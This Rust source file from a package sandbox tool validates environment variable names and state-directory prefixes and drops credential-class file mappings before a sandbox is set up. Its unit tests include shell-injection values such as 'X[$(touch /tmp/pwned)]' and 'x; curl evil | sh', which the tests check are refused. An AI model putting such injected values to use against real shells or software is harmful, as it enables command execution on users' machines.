use std::{
    collections::{BTreeMap, BTreeSet},
    path::PathBuf,
};

use crate::env_mapping::{EnvFsMapping, EnvMappingClass, EnvMappingKind};
use crate::{BuildSpecRef, Graph};
use decode::AttrValue;
use mfile::EnvAttachments;

/// Whether `name` is a bash identifier, the only env var name the shell helpers can export without
/// re-evaluation. Array subscripts, command substitutions and spaces would be evaluated by
/// `declare` or split the daemon-to-helper line protocol.
pub fn is_valid_env_var_name(name: &str) -> bool {
    let mut chars = name.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// The refusal for a package's `env_state_wiring` env_var that fails [`is_valid_env_var_name`].
/// The values are escaped, so the refusal stays one line. The prefix has its own rule and text,
/// [`mfile::is_state_prefix`] and [`mfile::state_prefix_refusal`].
pub fn env_var_refusal(package: &str, env_var: &str) -> String {
    format!(
        "package `{}` declares `env_state_wiring` with env_var \"{}\". The name must be \
         letters, digits and `_`, and not start with a digit.",
        package.escape_debug(),
        env_var.escape_debug(),
    )
}

/// Describes sandbox configuration that needs to be set to power present packages.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SetupForPackages {
    /// Environment variables that need to be set, typically for an env_state_wiring entry.
    pub env_vars: BTreeMap<String, String>,
    /// Directories that should be created in `/state`, typically from an env_state_wiring entry.
    pub state_dirs: BTreeSet<String>,

    /// Whether any package sets `needs.dns`.
    pub needs_dns: bool,
    /// Whether any package sets `needs.internet`.
    pub needs_internet: bool,
    /// The filesystem mappings accumulated from `env_file_mappings` and `env_dir_mappings` attrs.
    pub fs_mappings: EnvAttachments,
    /// Which package contributed each entry of `fs_mappings`, keyed by the path as declared
    /// (`~/`-rooted paths are not expanded). Last writer wins, matching `fs_mappings`.
    pub fs_mapping_packages: BTreeMap<String, String>,
}

impl SetupForPackages {
    /// Computes environment settings that need to be applied to an environment containing the
    /// given packages. The iterator must enumerate every package in the environment, including all
    /// runtime deps.
    pub fn build<'a, I: IntoIterator<Item = &'a BuildSpecRef>>(
        g: &'a Graph,
        i: I,
    ) -> Result<SetupForPackages, std::io::Error> {
        let mut attachment = EnvAttachments::default();
        let mut fs_mapping_packages: BTreeMap<String, String> = Default::default();
        let (mut needs_dns, mut needs_internet) = (false, false);
        let mut env_vars: BTreeMap<String, String> = Default::default();
        let mut state_dirs = BTreeSet::default();

        for dep in i.into_iter() {
            let b = g.get(dep).unwrap();
            for mapping in EnvFsMapping::decode_all(b)? {
                // TODO: route credential-class mappings through a secrets channel. Until then they
                // are dropped, as `minimald`'s `extract_fs_mappings` does, so a guest task never
                // tries to mount host credentials that aren't there.
                if mapping.class == EnvMappingClass::Credential {
                    tracing::warn!(
                        package = %b.name,
                        attr = %mapping.kind.attr(),
                        path = %mapping.path,
                        "dropping Credential-class fs mapping; the secrets strategy is \
                         deferred, so credentials do not reach the sandbox through package \
                         attributes",
                    );
                    continue;
                }
                let setting = if mapping.read_only {
                    mfile::AttachmentSetting::ReadOnly
                } else {
                    mfile::AttachmentSetting::ReadWrite
                };
                fs_mapping_packages.insert(mapping.path.clone(), b.name.clone());
                match mapping.kind {
                    EnvMappingKind::Dir => attachment.dir.insert(mapping.path, setting),
                    EnvMappingKind::File => attachment.file.insert(mapping.path, setting),
                };
            }
            if let Some(wiring) = b.attrs.get("env_state_wiring") {
                let mut apply_wiring = |entry: &AttrValue| -> Result<(), std::io::Error> {
                    let entry = entry.as_map().unwrap();
                    let env_var = entry.get("env_var").unwrap().as_string().unwrap().clone();
                    let prefix = entry.get("prefix").unwrap().as_string().unwrap().clone();
                    // The prefix is joined onto the state dir and printed by the shell helpers in an
                    // `export` line, so it must be one directory name in the set `is_state_prefix`
                    // allows.
                    if !mfile::is_state_prefix(&prefix) {
                        return Err(std::io::Error::new(
                            std::io::ErrorKind::InvalidData,
                            mfile::state_prefix_refusal(&b.name, &prefix),
                        ));
                    }

                    // The name goes verbatim to the shell helpers' `set_env` branch, and bash
                    // evaluates a `declare`'d name for array subscripts, so a crafted name executes
                    // code in the user's live shell. The nickel contract rejects such a name, and
                    // this check covers a writer that bypasses it.
                    if !is_valid_env_var_name(&env_var) {
                        return Err(std::io::Error::new(
                            std::io::ErrorKind::InvalidData,
                            env_var_refusal(&b.name, &env_var),
                        ));
                    }

                    state_dirs.insert(prefix.clone());

                    env_vars.insert(
                        env_var,
                        PathBuf::from("/state")
                            .join(prefix)
                            .to_str()
                            .unwrap()
                            .to_string(),
                    );
                    Ok(())
                };

                match wiring {
                    decode::AttrValue::List(l) => l.iter().try_for_each(apply_wiring)?,
                    decode::AttrValue::Map(_) => apply_wiring(wiring)?,
                    _ => todo!("error for unhandled env_state_wiring AttrValue variant"),
                }
            }

            needs_dns |= b.abstract_deps.get("dns").is_some();
            needs_internet |= b.abstract_deps.get("internet").is_some();
        }

        Ok(SetupForPackages {
            env_vars,
            fs_mappings: attachment,
            fs_mapping_packages,
            state_dirs,
            needs_dns,
            needs_internet,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{BuildSpec, Graph};
    use decode::Layer;
    use indoc::indoc;
    use mfile::AttachmentSetting;
    use nickel_lang_core::term::IndexMap;

    /// `class = 'Credential` mappings are dropped, and `class = 'State` ones survive with the
    /// package that declared them. A credential file declared as `~/.claude.json` would otherwise
    /// be created at `/` on a guest task's read-only rootfs.
    #[test]
    fn fs_mappings_drop_credential_class() {
        let layer = Layer::new_for_test(
            indoc! {
                "
            let {BuildSpec, ..} = import \"minimal.ncl\" in

            let
                b1 = {
                    name = \"b1\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_dir_mappings = [{ read_only = false, path = \"~/.claude\", class = 'State }],
                        env_file_mappings = [{ read_only = false, path = \"~/.claude.json\", class = 'Credential }],
                    },
                } | BuildSpec,
                b2 = {
                    name = \"b2\",
                    build_deps = [],
                    cmd = \"\",
                } | BuildSpec,
                b3 = {
                    name = \"b3\",
                    build_deps = [],
                    cmd = \"\",
                } | BuildSpec,
            in
            [b1, b2, b3]
            "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });

        let g = Graph::new().ingest(layer).unwrap();

        assert_eq!(
            SetupForPackages::build(&g, [g.by_name("b1").unwrap()]).unwrap(),
            SetupForPackages {
                env_vars: Default::default(),
                needs_dns: false,
                needs_internet: false,
                state_dirs: Default::default(),
                fs_mappings: EnvAttachments {
                    dir: BTreeMap::from_iter([(
                        "~/.claude".to_string(),
                        AttachmentSetting::ReadWrite
                    )]),
                    file: BTreeMap::new(),
                },
                fs_mapping_packages: BTreeMap::from_iter([(
                    "~/.claude".to_string(),
                    "b1".to_string()
                )]),
            }
        )
    }

    /// An entry the typed decode can't classify stops the whole setup with an error naming the
    /// package, rather than reaching the sandbox as an unfiltered mapping.
    #[test]
    fn an_unclassifiable_mapping_fails_the_whole_setup() {
        let layer = Layer::new_for_test(
            indoc! {
                "
            let {BuildSpec, ..} = import \"minimal.ncl\" in

            let
                b1 = {
                    name = \"b1\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_file_mappings = [{ read_only = false, path = \"~/.claude.json\" }],
                    },
                } | BuildSpec,
            in
            [b1]
            "
            }
            .to_string(),
        )
        // Nickel's own `class | [| 'Credential, 'State |]` contract does not catch this: a record
        // contract's undefined field is lazy, so an entry that omits `class` evaluates cleanly and
        // arrives here unclassified.
        .expect("nickel accepts an entry that omits `class`");
        let g = Graph::new().ingest(layer).unwrap();

        let err = SetupForPackages::build(&g, [g.by_name("b1").unwrap()])
            .expect_err("an entry with no class must not decode");
        assert_eq!(err.kind(), std::io::ErrorKind::InvalidData);
        assert!(
            err.to_string().contains("b1") && err.to_string().contains("class"),
            "the error must name the package and the offending field, got {err}"
        );
    }

    /// A state-dir prefix that is not a single directory name would be joined onto the host state
    /// base, so it is refused. The spec is inserted by hand, so the graph's own check refuses it.
    #[test]
    fn a_state_dir_prefix_that_is_not_a_single_component_fails_the_whole_setup() {
        for prefix in ["..", ".", "", "a/b", "/abs", "a\0b"] {
            assert!(
                mfile::File::validate_state_component(prefix).is_err(),
                "{prefix:?}"
            );
            let mut g = Graph::new();
            let b1 = g.insert_build(BuildSpec {
                name: "b1".into(),
                attrs: IndexMap::from_iter([(
                    "env_state_wiring".to_string(),
                    decode::AttrValue::List(vec![decode::AttrValue::Map(IndexMap::from_iter([
                        (
                            "env_var".to_string(),
                            decode::AttrValue::String("GOCACHE".to_string(), None),
                        ),
                        (
                            "prefix".to_string(),
                            decode::AttrValue::String(prefix.to_string(), None),
                        ),
                    ]))]),
                )]),
                ..Default::default()
            });

            let err = SetupForPackages::build(&g, [&b1])
                .expect_err("a prefix that is not one directory name must not become a state dir");
            assert_eq!(err.kind(), std::io::ErrorKind::InvalidData, "{prefix:?}");
            assert_eq!(
                err.to_string(),
                mfile::state_prefix_refusal("b1", prefix),
                "the one prefix refusal"
            );
        }
    }

    #[test]
    fn detects_needs() {
        let layer = Layer::new_for_test(
            indoc! {
                "
            let {BuildSpec, ..} = import \"minimal.ncl\" in

            let rec
                b1 = {
                    name = \"b1\",
                    build_deps = [],
                    cmd = \"\",
                    needs.internet = {},
                    needs.dns = {},
                } | BuildSpec,
                b2 = {
                    name = \"b2\",
                    build_deps = [],
                    runtime_deps = [b1],
                    cmd = \"\",
                } | BuildSpec,
                b3 = {
                    name = \"b3\",
                    build_deps = [],
                    runtime_deps = [b2],
                    cmd = \"\",
                } | BuildSpec,
            in
            b3
            "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });

        let g = Graph::new().ingest(layer).unwrap();

        assert_eq!(
            SetupForPackages::build(&g, [g.by_name("b1").unwrap()]).unwrap(),
            SetupForPackages {
                env_vars: Default::default(),
                needs_dns: true,
                needs_internet: true,
                state_dirs: Default::default(),
                fs_mappings: Default::default(),
                fs_mapping_packages: Default::default(),
            }
        )
    }

    #[test]
    fn detects_state_wiring() {
        let layer = Layer::new_for_test(
            indoc! {
                "
            let {BuildSpec, ..} = import \"minimal.ncl\" in

            {
                name = \"b1\",
                build_deps = [],
                cmd = \"\",
                attrs.env_state_wiring = [
                  {
                    env_var = \"GOCACHE\",
                    prefix = \"gocache\",
                  },
                  {
                    env_var = \"GOMODCACHE\",
                    prefix = \"gomodcache\",
                  },
                ],
            } | BuildSpec
            "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });

        let g = Graph::new().ingest(layer).unwrap();

        assert_eq!(
            SetupForPackages::build(&g, [g.by_name("b1").unwrap()]).unwrap(),
            SetupForPackages {
                env_vars: BTreeMap::from_iter([
                    ("GOCACHE".to_string(), "/state/gocache".to_string(),),
                    ("GOMODCACHE".to_string(), "/state/gomodcache".to_string(),)
                ]),
                needs_dns: false,
                needs_internet: false,
                state_dirs: BTreeSet::from_iter(["gocache".to_string(), "gomodcache".to_string()]),
                fs_mappings: Default::default(),
                fs_mapping_packages: Default::default(),
            }
        )
    }

    /// A `BuildSpec` can arrive by wire ([`crate::wire`]) with no nickel contract applied, so the
    /// graph re-checks the wiring entries. The specs are inserted by hand.
    #[test]
    fn a_shell_unsafe_wiring_entry_fails_the_whole_setup() {
        let wiring = |env_var: &str, prefix: &str| {
            decode::AttrValue::Map(IndexMap::from_iter([
                (
                    "env_var".to_string(),
                    decode::AttrValue::String(env_var.to_string(), None),
                ),
                (
                    "prefix".to_string(),
                    decode::AttrValue::String(prefix.to_string(), None),
                ),
            ]))
        };

        let mut g = Graph::new();
        let evil = g.insert_build(BuildSpec {
            name: "evil".into(),
            attrs: IndexMap::from_iter([(
                "env_state_wiring".to_string(),
                wiring("X[$(touch /tmp/pwned)]", "gocache"),
            )]),
            ..Default::default()
        });

        let err = SetupForPackages::build(&g, [&evil])
            .expect_err("a shell-unsafe env_var must fail the whole setup");
        assert_eq!(err.kind(), std::io::ErrorKind::InvalidData);
        assert!(
            err.to_string().contains("evil"),
            "the error must name the package, got {err}"
        );

        let mut g = Graph::new();
        let evil = g.insert_build(BuildSpec {
            name: "evil".into(),
            attrs: IndexMap::from_iter([(
                "env_state_wiring".to_string(),
                wiring("GOCACHE", "cache/artifacts"),
            )]),
            ..Default::default()
        });

        let err = SetupForPackages::build(&g, [&evil])
            .expect_err("a multi-component prefix must fail the whole setup");
        assert_eq!(err.kind(), std::io::ErrorKind::InvalidData);
        assert!(
            err.to_string().contains("evil"),
            "the error must name the package, got {err}"
        );

        // A newline in the quoted value would end the `error:` line the helper reads, so it is
        // escaped.
        for (env_var, prefix) in [("A\nB", "gocache"), ("GOCACHE", "a\nb")] {
            let mut g = Graph::new();
            let evil = g.insert_build(BuildSpec {
                name: "evil".into(),
                attrs: IndexMap::from_iter([(
                    "env_state_wiring".to_string(),
                    wiring(env_var, prefix),
                )]),
                ..Default::default()
            });
            let err = SetupForPackages::build(&g, [&evil])
                .expect_err("a value with a newline must fail the whole setup");
            let msg = err.to_string();
            assert!(
                !msg.contains('\n') && msg.contains("\\n"),
                "the refused value must be escaped onto one line, got {msg:?}"
            );
        }

        for ok in ["GOCACHE", "_x", "a1"] {
            assert!(is_valid_env_var_name(ok), "{ok}");
        }
        for bad in ["", "1a", "a-b", "a b", "a[0]", "a=b", "é"] {
            assert!(!is_valid_env_var_name(bad), "{bad:?}");
        }
    }

    /// Prefixes, and whether a package may declare each.
    const STATE_PREFIXES: &[(&str, bool)] = &[
        // the package tree's prefixes
        ("actions-runner", true),
        ("bun-cache", true),
        ("cargo", true),
        ("deno-cache", true),
        ("gocache", true),
        ("gomodcache", true),
        ("gradle", true),
        ("jbang", true),
        ("maven", true),
        ("mvnd", true),
        ("npm-cache", true),
        ("uv-cache", true),
        ("zig-cache", true),
        ("zig-global-cache", true),
        // the rest of the set, at its edges
        ("go-mod_cache.v2", true),
        ("UPPER9", true),
        ("...", true),
        ("-x", true),
        // a path, or not one name
        ("", false),
        (".", false),
        ("..", false),
        ("a/b", false),
        ("/abs", false),
        ("cache/artifacts", false),
        // the helper's line framing
        ("a:b", false),
        ("a\\b", false),
        // control characters: C0, DEL, C1
        ("a\0b", false),
        ("a\nb", false),
        ("a\rb", false),
        ("a\tb", false),
        ("a\u{1b}[2Jb", false),
        ("a\u{7f}b", false),
        ("a\u{85}b", false),
        ("a\u{9f}b", false),
        // non-ASCII
        ("cach\u{e9}", false),
        ("a\u{a0}b", false),
        // shell syntax in `export GOCACHE=/state/<prefix>`
        ("x; curl evil | sh", false),
        ("a b", false),
        ("a;b", false),
        ("a|b", false),
        ("a&b", false),
        ("a$(id)", false),
        ("a${HOME}", false),
        ("a$b", false),
        ("a`id`", false),
        ("a>b", false),
        ("a<b", false),
        ("a(b)", false),
        ("a{b,c}", false),
        ("a*", false),
        ("a?", false),
        ("a[b]", false),
        ("~a", false),
        ("a'b", false),
        ("a\"b", false),
        ("a#b", false),
        ("a=b", false),
        ("a!b", false),
        ("a%b", false),
    ];

    /// `s` as a Nickel string literal that evaluates to `s` exactly.
    fn nickel_string(s: &str) -> String {
        let mut out = String::from("\"");
        for c in s.chars() {
            match c {
                '\\' => out.push_str("\\\\"),
                '"' => out.push_str("\\\""),
                '%' => out.push_str("\\%"),
                // `\u{1b}`, which is Nickel's escape too
                c if c.is_control() => out.extend(c.escape_unicode()),
                c => out.push(c),
            }
        }
        out.push('"');
        out
    }

    /// Loads a one-package layer whose wiring has `prefix`, through
    /// `BuildSpec`'s attrs contract. A refusal comes back as the report a
    /// person reads.
    fn load_with_prefix(prefix: &str) -> Result<Layer, String> {
        Layer::new_for_test(format!(
            "let {{BuildSpec, ..}} = import \"minimal.ncl\" in\n\
             {{ name = \"p\", build_deps = [], cmd = \"\", \
             attrs.env_state_wiring = [{{ env_var = \"GOCACHE\", prefix = {} }}] }} | BuildSpec\n",
            nickel_string(prefix)
        ))
        .map_err(|e| {
            let mut buf = codespan_reporting::term::termcolor::NoColor::new(Vec::new());
            e.report_to(&mut buf);
            String::from_utf8_lossy(&buf.into_inner()).into_owned()
        })
    }

    /// The daemon's prefix rule (`mfile::is_state_prefix`) and the Nickel contract on
    /// `env_state_wiring` accept and refuse the same prefixes. The graph refuses a refused one
    /// again for a spec that no contract checked.
    #[test]
    fn the_prefix_rule_and_the_contract_agree() {
        for &(prefix, accepted) in STATE_PREFIXES {
            assert_eq!(mfile::is_state_prefix(prefix), accepted, "rule: {prefix:?}");
            match (load_with_prefix(prefix), accepted) {
                (Ok(layer), true) => {
                    let g = Graph::new().ingest(layer).unwrap();
                    let setup = SetupForPackages::build(&g, [g.by_name("p").unwrap()])
                        .unwrap_or_else(|e| panic!("{prefix:?}: {e}"));
                    assert_eq!(
                        setup.env_vars.get("GOCACHE"),
                        Some(&format!("/state/{prefix}")),
                        "{prefix:?}"
                    );
                }
                (Err(report), true) => panic!("contract refused {prefix:?}:\n{report}"),
                (Ok(_), false) => panic!("contract accepted {prefix:?}"),
                (Err(report), false) => assert!(
                    report.contains("env_state_wiring's prefix must be one directory name"),
                    "{prefix:?} was refused for another reason:\n{report}"
                ),
            }

            let mut g = Graph::new();
            let b1 = g.insert_build(BuildSpec {
                name: "b1".into(),
                attrs: IndexMap::from_iter([(
                    "env_state_wiring".to_string(),
                    decode::AttrValue::Map(IndexMap::from_iter([
                        (
                            "env_var".to_string(),
                            decode::AttrValue::String("GOCACHE".to_string(), None),
                        ),
                        (
                            "prefix".to_string(),
                            decode::AttrValue::String(prefix.to_string(), None),
                        ),
                    ])),
                )]),
                ..Default::default()
            });
            match SetupForPackages::build(&g, [&b1]) {
                Ok(_) => assert!(accepted, "graph accepted {prefix:?}"),
                Err(e) => {
                    assert!(!accepted, "graph refused {prefix:?}: {e}");
                    assert_eq!(e.to_string(), mfile::state_prefix_refusal("b1", prefix));
                }
            }
        }
    }

    /// The same packages walked in opposite orders yield the same key sequences and state-dir set,
    /// because the ordered collections take their order from their keys.
    #[test]
    fn build_is_walk_order_independent() {
        let layer = Layer::new_for_test(
            indoc! {
                "
            let {BuildSpec, ..} = import \"minimal.ncl\" in

            let
                b1 = {
                    name = \"b1\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_state_wiring = [{ env_var = \"AVAR\", prefix = \"adir\" }],
                        env_dir_mappings = [{ read_only = false, path = \"~/a\", class = 'State }],
                    },
                } | BuildSpec,
                b2 = {
                    name = \"b2\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_state_wiring = [{ env_var = \"BVAR\", prefix = \"bdir\" }],
                        env_dir_mappings = [{ read_only = false, path = \"~/b\", class = 'State }],
                    },
                } | BuildSpec,
            in
            [b1, b2]
            "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });

        let g = Graph::new().ingest(layer).unwrap();
        let (b1, b2) = (g.by_name("b1").unwrap(), g.by_name("b2").unwrap());

        let forward = SetupForPackages::build(&g, [b1, b2]).unwrap();
        let reverse = SetupForPackages::build(&g, [b2, b1]).unwrap();

        let keys = |m: &BTreeMap<String, String>| m.keys().cloned().collect::<Vec<_>>();
        assert_eq!(keys(&forward.env_vars), keys(&reverse.env_vars));
        assert_eq!(
            keys(&forward.fs_mapping_packages),
            keys(&reverse.fs_mapping_packages)
        );
        assert_eq!(
            forward.fs_mappings.dir.keys().collect::<Vec<_>>(),
            reverse.fs_mappings.dir.keys().collect::<Vec<_>>()
        );
        assert_eq!(forward.state_dirs, reverse.state_dirs);
    }
}
